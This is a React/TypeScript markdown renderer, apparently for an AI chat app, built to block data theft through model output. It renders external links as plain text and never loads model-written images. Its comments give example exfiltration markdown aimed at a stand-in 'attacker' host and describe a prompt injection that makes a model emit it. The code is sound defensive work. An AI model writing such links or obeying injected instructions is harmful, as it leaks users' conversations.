import ReactMarkdown, { type Components } from 'react-markdown'
import type { ReactNode } from "react";
import remarkGfm from "remark-gfm";

type Props = {
    content: string
    // Replace the rendering of some elements, e.g. the links of the cited sources.
    components?: Components
}

/** A path of the app ("/…", not "//host") or an anchor of the page. */
function isInternalHref(href: string | undefined): boolean {
    return !!href && (/^\/(?![/\\])/.test(href) || href.startsWith("#"));
}

/**
 * Links written in the text: only those inside the app are clickable. An external one is shown with its URL in clear,
 * not clickable: a prompt injection hidden in a document could make the model write [Voir](https://attacker/?d=<data>).
 */
export function SafeLink({ href, children }: { href?: string; children?: ReactNode }) {
    if (isInternalHref(href)) {
        return (
            <a href={href} target="_blank" rel="noopener noreferrer" className="font-medium underline underline-offset-4 hover:text-primary">
                {children}
            </a>
        );
    }

    const text = typeof children === "string" ? children : null;
    return (
        <span>
            {children}
            {href && href !== text && <span className="break-all text-muted-foreground"> ({href})</span>}
        </span>
    );
}

export function Markdown({ content, components }: Props) {
    return (
        <ReactMarkdown
            remarkPlugins={[remarkGfm]}
            components={{
                // Titres
                h1: ({ children }) => (
                    <h1 className="mt-8 mb-4 text-2xl font-semibold tracking-tight first:mt-0">
                        {children}
                    </h1>
                ),

                h2: ({ children }) => (
                    <h2 className="mt-7 mb-3 text-xl font-semibold tracking-tight first:mt-0">
                        {children}
                    </h2>
                ),

                h3: ({ children }) => (
                    <h3 className="mt-6 mb-2 text-lg font-semibold first:mt-0">
                        {children}
                    </h3>
                ),

                h4: ({ children }) => (
                    <h4 className="mt-5 mb-2 text-base font-semibold first:mt-0">
                        {children}
                    </h4>
                ),

                h5: ({ children }) => (
                    <h5 className="mt-4 mb-2 text-sm font-semibold first:mt-0">
                        {children}
                    </h5>
                ),

                h6: ({ children }) => (
                    <h6 className="mt-4 mb-2 text-sm font-medium text-muted-foreground first:mt-0">
                        {children}
                    </h6>
                ),

                // Texte
                p: ({ children }) => (
                    <p className="mb-4 last:mb-0">
                        {children}
                    </p>
                ),

                strong: ({ children }) => (
                    <strong className="font-semibold">
                        {children}
                    </strong>
                ),

                em: ({ children }) => (
                    <em className="italic">
                        {children}
                    </em>
                ),

                del: ({ children }) => (
                    <del className="text-muted-foreground line-through">
                        {children}
                    </del>
                ),

                // Liens
                a: ({ children, href }) => <SafeLink href={href}>{children}</SafeLink>,

                // Listes
                ul: ({ children }) => (
                    <ul className="mb-4 list-disc space-y-1 pl-6">
                        {children}
                    </ul>
                ),

                ol: ({ children }) => (
                    <ol className="mb-4 list-decimal space-y-1 pl-6">
                        {children}
                    </ol>
                ),

                li: ({ children }) => (
                    <li className="pl-1">
                        {children}
                    </li>
                ),

                // Citation
                blockquote: ({ children }) => (
                    <blockquote className="my-5 border-l-2 pl-4 text-muted-foreground">
                        {children}
                    </blockquote>
                ),

                // Séparateur
                hr: () => (
                    <hr className="my-6 border-border" />
                ),

                // Code
                code: ({ children, className }) => {
                    const isCodeBlock = className?.includes("language-");

                    if (isCodeBlock) {
                        return (
                            <code className="font-mono text-sm leading-6">
                                {children}
                            </code>
                        );
                    }

                    return (
                        <code className="rounded-md bg-muted px-1.5 py-0.5 font-mono text-[0.9em]">
                            {children}
                        </code>
                    );
                },

                pre: ({ children }) => (
                    <pre className="my-5 overflow-x-auto rounded-xl border bg-muted/50 p-4">
                        {children}
                    </pre>
                ),

                // Tableaux GFM
                table: ({ children }) => (
                    <div className="my-5 w-full overflow-x-auto rounded-lg border">
                        <table className="w-full border-collapse text-sm">
                            {children}
                        </table>
                    </div>
                ),

                thead: ({ children }) => (
                    <thead className="bg-muted/50">
                        {children}
                    </thead>
                ),

                tbody: ({ children }) => (
                    <tbody className="divide-y divide-border">
                        {children}
                    </tbody>
                ),

                tr: ({ children }) => (
                    <tr>
                        {children}
                    </tr>
                ),

                th: ({ children }) => (
                    <th className="border-b px-4 py-2.5 text-left font-semibold">
                        {children}
                    </th>
                ),

                td: ({ children }) => (
                    <td className="px-4 py-2.5 align-top">
                        {children}
                    </td>
                ),

                // Images written by the model are never loaded: a prompt injection hidden in a document could make
                // it write ![](https://attacker/?d=<conversation>) and the browser would send the data at once.
                img: ({ alt }) => <span>{alt}</span>,

                ...components,
            }}>{content}</ReactMarkdown>
    );
}